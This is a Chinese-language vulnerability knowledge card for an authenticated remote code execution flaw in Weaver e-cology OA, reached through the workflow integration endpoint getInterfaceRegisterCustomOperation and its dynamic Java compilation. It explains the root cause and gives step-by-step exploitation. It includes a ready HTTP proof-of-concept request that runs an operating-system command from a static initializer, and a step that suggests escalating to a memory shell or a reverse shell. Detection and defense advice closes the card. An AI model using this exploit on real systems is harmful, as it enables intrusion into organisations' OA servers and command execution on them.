---
id: web-java-component-weaver-ecology-javacode-dynamicengine-backend-rce
title: 泛微 e-cology 后台 JavaCodeToObject 动态编译 RCE：getInterfaceRegisterCustomOperation 的 javaCode 经 newInstance 静态块执行
type: scenario
domain: web
path: web/java/component
technique: weaver-ecology-javacode-dynamicengine-backend-rce
aliases:
- 某微 1day 后台 RCE
- InterfaceRegisterCustomOperationCmd RCE
- DynamicEngine javaCodeToObject
- 泛微工作流自定义操作代码执行
- javacode 静态代码块 RCE
tags:
- java
- weaver
- ecology
- oa
- workflow
- dynamic-compile
- newinstance
- rce
- authenticated
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V793
  verified_at: '2026-11-15T01:53:39+08:00'
  notes: 已对照原文与图01-15核对：DynamicEngine.javaCodeToObject 用 ToolProvider.getSystemJavaCompiler 编译、DynamicClassLoader.loadClass 后 newInstance（图01）；WorkflowActionAction @Path /integration/workflowflow 与 getInterfaceRegisterCustomOperation 入口（图03/04）；execute 首行 checkUserRight(intergration:formactionsetting)（图05/09）；method=add/actionid 非空/classname startsWith 与 indexOf 双条件/javaCode 与 dtinfo_CustomParameterData 解析（图09-12）；双前缀 classname 与 package 对齐的 PoC 及先 status:-1、补 dtinfo 后 ret:true/relatedId:94 与原文一致（图13-15）；e-cology 产品判定依据仅 Cookie ecology_JSessionid/loginidweaver 与 weaver.interfaces 类名前缀（原文称某微），执行 calc.exe 未复现
---

## 一句话结论

泛微 e-cology 系 OA 的集成工作流接口 `POST /api/integration/workflowflow/getInterfaceRegisterCustomOperation` 在通过 `HrmUserVarify.checkUserRight("intergration:formactionsetting")` 校验后，会把请求参数 `javaCode` 交给 `DynamicEngine.javaCodeToObject` 用系统 Java 编译器动态编译、再由 `DynamicClassLoader` 加载并 `newInstance()`；攻击者把命令放在类的 `static{}` 静态代码块里，实例化时类初始化即触发任意命令执行。

## 原理

- **入口与鉴权**：`WorkflowActionAction` 类映射 `/integration/workflowflow`，方法 `getInterfaceRegisterCustomOperation` 先用 `HrmUserVarify.getUser` 取当前用户，再进入 `InterfaceRegisterCustomOperationCmd.execute`；该命令第一步就检查 `HrmUserVarify.checkUserRight("intergration:formactionsetting", this.user)`，不满足直接返回无权限。因此这是需要登录且具备集成表单设置权限的后台 RCE，而不是未授权漏洞。
- **参数路由**：`execute` 从 `params.get("method")` 取值，等于 `add` 时进入新增分支；此时读 `actionid`（为空则直接返回无权限）、`classname`（var18）、`javaCode`（var20）。`classname` 必须满足两个字符串条件才能走到目标 sink：先要 `startsWith("weaver.interfaces.workflow.action.javacode.Action")` 避开 `Class.forName(classname).newInstance()` 异常分支，再要 `indexOf("weaver.interfaces.workflow.action.javacode") != -1` 进入 `DynamicEngine` 分支。
- **动态编译 sink**：`DynamicEngine.javaCodeToObject(var18, var20)` 内部用 `ToolProvider.getSystemJavaCompiler()` 创建 `JavaCompiler`，把 `var20`（Java 源码）包成 `CharSequenceJavaFileObject`，带 `-classpath` 编译；成功后用 `DynamicClassLoader.loadClass(var18, classObject)` 按 `classname` 加载，并调用 `Class.newInstance()`。
- **为什么命令会执行**：JVM 在首次主动使用类（`newInstance`）前会执行类初始化，即 `static {}` 静态代码块；攻击者把 `Runtime.getRuntime().exec(...)` 写在静态块中，无需入口方法、无需反射，实例化动作本身就触发命令。`javaCode` 里的 `package` 与 `public class` 必须与 `classname` 对齐，否则编译器/类加载器找不到类。
- **classname 重复前缀技巧**：`classname=weaver.interfaces.workflow.action.javacode.Action.weaver.interfaces.workflow.action.javacode.Test`，用 `.` 把目标前缀再接一次，既满足 `startsWith` 又让 `indexOf` 命中，同时得到合法全限定类名；`javaCode` 中声明 `package weaver.interfaces.workflow.action.javacode.Action.weaver.interfaces.workflow.action.javacode; public class Test {...}`。
- **必须带的参数**：`dtinfo_CustomParameterData` 会被 `JSONArray.fromObject` 解析，缺失或解析失败会走到异常分支返回 `status=-1`；原文实际发包失败后补上 `dtinfo_CustomParameterData=11` 才成功，这表明 PoC 需要同时满足参数解析路径，而不是只满足动态编译分支。

## 触发条件

- 目标为采用该工作流集成接口的泛微 e-cology 系 OA（原文称某微，Cookie 含 `ecology_JSessionid`/`loginidweaver`，类名前缀 `weaver.interfaces...`）。
- 攻击者持有有效后台会话，且账号具备 `intergration:formactionsetting` 权限（集成表单设置）；权限不足会被 `checkUserRight` 拦截。
- 服务端运行在完整 JDK 上，`ToolProvider.getSystemJavaCompiler()` 可用（仅 JRE 时编译失败）。
- 请求同时满足 `method=add`、`actionid` 非空、`classname` 前缀条件与 `dtinfo_CustomParameterData` 可解析。

## 利用步骤

1. 以具备集成表单设置权限的账号登录，取得 `ecology_JSessionid`/`JSESSIONID` 等 Cookie。
2. 构造 `classname`：在 `weaver.interfaces.workflow.action.javacode.Action` 后再接一次 `.weaver.interfaces.workflow.action.javacode.<类名>`，使 `startsWith` 与 `indexOf` 两个判断都通过。
3. 构造 `javaCode`：`package` 声明与 `classname` 去掉类名后的前缀一致，`public class <类名>` 内用 `static { Runtime.getRuntime().exec(...) }` 放置命令。
4. 发送 `POST /api/integration/workflowflow/getInterfaceRegisterCustomOperation`，表单参数 `method=add&actionid=1&classname=<上述类名>&dtinfo_CustomParameterData=11&javaCode=<源码>`。
5. 以响应判断：成功返回 `{"ret":true,"relatedId":<id>,"status":"1"}`；`status=-1` 时逐项检查权限、`actionid`、`classname` 前缀、`dtinfo_CustomParameterData` 与源码包名。
6. 验证命令执行后，按授权范围做只读回显测试；如需继续利用，可改写静态块为下载/部署内存马或反弹 Shell，注意该类会被写入动作配置，事后应清理。

## PoC

```http
POST /api/integration/workflowflow/getInterfaceRegisterCustomOperation HTTP/1.1
Host: target
Cookie: ecology_JSessionid=<session>; JSESSIONID=<session>; loginidweaver=1
Content-Type: application/x-www-form-urlencoded

method=add&actionid=1&classname=weaver.interfaces.workflow.action.javacode.Action.weaver.interfaces.workflow.action.javacode.Test&dtinfo_CustomParameterData=11&javaCode=package%20weaver.interfaces.workflow.action.javacode.Action.weaver.interfaces.workflow.action.javacode%3B%0Aimport%20java.io.IOException%3B%0Apublic%20class%20Test%20%7B%0A%20%20static%20%7B%0A%20%20%20%20try%20%7B%20Runtime.getRuntime().exec(%22whoami%22)%3B%20%7D%20catch%20(IOException%20e)%20%7B%20e.printStackTrace()%3B%20%7D%0A%20%20%7D%0A%7D
```

```text
成功响应示例：{"ret":true,"relatedId":94,"status":"1"}
失败响应示例：{"status":"-1"} —— 检查 checkUserRight 权限、actionid 非空、classname 双重前缀、dtinfo_CustomParameterData 与 javaCode 包名/类名
```

## 变体与关联

- 同产品其他入口/链：[[web-java-component-weaver-ecology-bshservlet-invoker-rce]] 是 Resin invoker 未授权 BshServlet；[[web-java-deserialization-xstream-weaver-workflowservicexml-unauth-rce]] 是工作流 XML XStream 反序列化；本卡是后台集成工作流的动态编译 sink，入口与鉴权要求不同。
- 同 sink 泛化：任何暴露「用户可控源码 + 系统编译器 + newInstance」的后台接口都可套用静态块执行思路；排查关键词 `ToolProvider.getSystemJavaCompiler`、`JavaCompiler.getTask`、`Class.newInstance`、`DynamicClassLoader`。
- 关联：拿到后台会话的入口见泛微登录绕过/弱口令类卡；命令执行后的内存马写入可参考 Java 反序列化/表达式注入类内存马卡。
- 边界：账号无 `intergration:formactionsetting` 权限、服务端为 JRE 无编译器、接口被网关拦截或 `javaCode` 包名与 `classname` 不一致时失败。

## 检测与防御

- 检测：`/api/integration/workflowflow/getInterfaceRegisterCustomOperation` 出现 `method=add` 且 `javaCode` 含 `package`/`static`/`Runtime.getRuntime` 的请求；应用日志出现 `DynamicEngine>>编译异常`；工作流动作表新增来源异常的记录。
- 防御：升级到修复版本并收紧该接口权限；对 `javaCode` 参数做白名单/禁用动态编译；以最小权限运行应用；后台管理面不暴露公网，启用 MFA 与登录审计。
- 加固：生产环境使用 JRE 或移除 `ToolProvider` 可用性可作为缓解，但不能替代补丁；限制 `intergration:formactionsetting` 权限授予范围，定期审计后台账号。
